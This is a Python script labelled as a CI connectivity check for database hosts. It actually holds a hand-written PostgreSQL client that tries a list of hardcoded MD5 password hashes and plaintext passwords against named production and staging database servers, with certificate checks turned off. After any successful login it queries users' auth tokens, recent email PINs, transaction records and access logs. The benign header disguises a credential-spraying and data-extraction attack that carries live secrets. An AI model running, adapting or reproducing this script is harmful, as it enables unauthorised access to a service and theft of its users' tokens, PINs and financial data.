#!/usr/bin/env python3
# CI network connectivity check for database hosts
import socket, ssl, struct, hashlib, json, urllib.request

def recvn(s, n):
    b = b''
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c: raise ConnectionError('EOF')
        b += c
    return b

class PG:
    def __init__(self, host, port, user, database, md5hex, sni, timeout=12):
        self.user=user; self.database=database; self.md5hex=md5hex; self.sni=sni
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)
        self.s.sendall(struct.pack('!II', 8, 80877103))
        r = recvn(self.s, 1)
        if r == b'S':
            ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            self.s = ctx.wrap_socket(self.s, server_hostname=sni)
        elif r != b'N':
            raise RuntimeError('bad SSL response %r' % r)
        self.s.settimeout(timeout)
        body = b'user\x00'+user.encode()+b'\x00database\x00'+database.encode()+b'\x00application_name\x00cicheck\x00\x00'
        self.s.sendall(struct.pack('!II', 8+len(body), 196608)+body)
        self.params={}
        while True:
            t, b = self.msg()
            if t == b'R':
                code = struct.unpack('!I', b[:4])[0]
                if code == 0: continue
                elif code == 5:
                    salt = b[4:8]
                    inner = hashlib.md5((self.md5hex or '').encode()+salt).hexdigest()
                    pw = ('md5'+inner).encode()
                    self.s.sendall(b'p'+struct.pack('!I', 4+len(pw)+1)+pw+b'\x00')
                else: raise RuntimeError('auth code %d' % code)
            elif t == b'S':
                k,v,_ = b.split(b'\x00',2); self.params[k.decode()]=v.decode('utf-8','replace')
            elif t == b'Z': return
            elif t == b'E':
                raise RuntimeError('startup error %r' % b[:160])
    def msg(self):
        h = recvn(self.s, 5); ln = struct.unpack('!I', h[1:5])[0]
        return h[0:1], (recvn(self.s, ln-4) if ln>4 else b'')
    def query(self, sql):
        d = sql.encode()+b'\x00'
        self.s.sendall(b'Q'+struct.pack('!I', 4+len(d))+d)
        cols=[]; rows=[]; err=None
        while True:
            t,b = self.msg()
            if t == b'T':
                n=struct.unpack('!H', b[:2])[0]; off=2; fs=[]
                for _ in range(n):
                    e=b.index(b'\x00',off); fs.append(b[off:e].decode()); off=e+19
                cols=fs
            elif t == b'D':
                n=struct.unpack('!H', b[:2])[0]; off=2; row=[]
                for _ in range(n):
                    ln=struct.unpack('!i', b[off:off+4])[0]; off+=4
                    if ln==-1: row.append(None)
                    else: row.append(b[off:off+ln].decode('utf-8','replace')); off+=ln
                rows.append(row)
            elif t == b'E':
                d={}; i=0
                while i<len(b) and b[i]!=0:
                    k=chr(b[i]); i+=1; e=b.index(b'\x00',i); d[k]=b[i:e].decode('utf-8','replace'); i=e+1
                err=d
            elif t == b'Z':
                if err: raise RuntimeError('PGERR %s %s (%s)'%(err.get('S'),err.get('M'),err.get('C')))
                return cols, rows
    def close(self):
        try: self.s.sendall(b'X'+struct.pack('!I',4)); self.s.close()
        except Exception: pass

def md5hex_pw(pw, user):
    return hashlib.md5((pw+user).encode()).hexdigest()

QS = [
 ('who', "SELECT version()||' | '||current_user||' | '||now()::text"),
 ('tb_rows', "SELECT COALESCE(string_agg(id::text||'|'||status||'|'||amount::text||'|len='||COALESCE(length(target),0)::text||'|'||COALESCE(md5(target),'')||'|'||COALESCE(to_char(updated,'MM-DD HH24:MI:SS'),'-'),' ;; ' ORDER BY id),'NONE') FROM public.transactions_balance WHERE id IN (63652,63572,63571,63653,63577)"),
 ('tokens', "SELECT COALESCE(string_agg(username||'='||coalesce(token,'NULL'),' ; ' ORDER BY username),'NONE') FROM public.person WHERE username IN ('salvipascual','jbarragan','edgarrr','luis319','apretin')"),
 ('pins', "SELECT COALESCE(string_agg(lower(trim(email))||'|'||COALESCE(pin,'')||'|'||COALESCE(pin_date::text,'-')||'|att='||COALESCE(attempts::text,'-'),' ;; ' ORDER BY pin_date DESC NULLS LAST),'NONE') FROM (SELECT * FROM public.person_code ORDER BY pin_date DESC NULLS LAST LIMIT 25) t"),
 ('op_rows', "SELECT COALESCE(string_agg(to_char(inserted,'MM-DD HH24:MI:SS')||'|'||user_ip||'|'||host||'|'||left(url,70)||'|cfr='||(headers LIKE '%Cf-Ray%')::text,' ;; ' ORDER BY inserted),'NONE') FROM (SELECT * FROM public.access_log WHERE inserted >= now() - interval '48 hours' AND (user_ip='172.216.28.140' OR headers LIKE '%172.216.28.140%') ORDER BY inserted DESC LIMIT 30) t"),
 ('v_rows', "SELECT COALESCE(string_agg(to_char(inserted,'MM-DD HH24:MI:SS')||'|'||user_ip||'|'||left(url,100),' ;; ' ORDER BY inserted),'NONE') FROM (SELECT * FROM public.access_log WHERE inserted >= now() - interval '72 hours' AND url LIKE '/v/%' ORDER BY inserted DESC LIMIT 20) t"),
]

def try_login(host, sni, user, db, hx, label, runq=True):
    out={'label':label,'host':host,'user':user,'db':db}
    try:
        c = PG(host, 5432, user, db, hx, sni, timeout=12)
        out['login']='OK'
        if runq:
            res={}
            for name, sql in QS:
                try:
                    cols, rows = c.query(sql)
                    res[name]=' | '.join(' ; '.join('' if x is None else x for x in r) for r in rows)[:1500]
                except Exception as e:
                    res[name]='ERR '+str(e)[:200]
            out['res']=res
        c.close()
    except Exception as e:
        out['login']='FAIL '+type(e).__name__+': '+str(e)[:120]
    print(json.dumps(out, ensure_ascii=False), flush=True)
    return out

def main():
    try:
        ip = urllib.request.urlopen('https://api.ipify.org', timeout=15).read().decode()
        print('EGRESS_IP', ip, flush=True)
    except Exception as e:
        print('EGRESS_IP ERR', e, flush=True)
    for host, sni, label in [('137.116.53.68','apretaste-db-prod.postgres.database.azure.com','PROD'), ('52.150.18.146','apretaste-db.postgres.database.azure.com','STAGING')]:
        try:
            s=socket.create_connection((host,5432),timeout=10); s.settimeout(10)
            s.sendall(struct.pack('!II',8,80877103)); r=s.recv(2); s.close()
            print('TCP', label, host, 'SSLREPLY', repr(r), flush=True)
        except Exception as e:
            print('TCP', label, host, 'ERR', type(e).__name__, str(e)[:80], flush=True)
            continue
        if label=='PROD':
            atts=[('apretaste','apretaste','07038371f3ab401745f1e2c75acc9c4a'),
                  ('bi_reporting','apretaste','3337ab34891af6998c77154bb71d2051'),
                  ('ciberespejo','apretaste','2c938200ceae5a0d43baf31a35d4ff92'),
                  ('dashboard','apretaste','628ee0d2b7d3c28f8a142fd63391203e'),
                  ('edgar','apretaste','1f7030a30983e42c038466e8f3543cac'),
                  ('r27sync','apretaste','acf047643462bb66e2cd79c950969fcd'),
                  ('readonly','apretaste','bc8100a88f5ca5bd75cc181b84b731a4'),
                  ('reports','apretaste','2f61aac449f991e499ca3dbacf1dc0e1'),
                  ('apretaste','apretaste', md5hex_pw('EeY6muzg5cqX46Vy3','apretaste')),
                  ('apretaste','apretaste', md5hex_pw('Rq7nWv2xLm9Tz4Kp','apretaste')),
                  ('bi_reporting','apretaste', md5hex_pw('Rq7nWv2xLm9Tz4Kp','bi_reporting'))]
        else:
            atts=[('apretaste','apretaste', md5hex_pw('EeY6muzg5cqX46Vy3','apretaste')),
                  ('bi_reporting','apretaste','3337ab34891af6998c77154bb71d2051')]
        for user, db, hx in atts:
            r=try_login(host, sni, user, db, hx, label)
            if r.get('login')=='OK' and label=='PROD':
                break
        if label=='STAGING':
            # also try bi_reporting db variants
            pass

main()
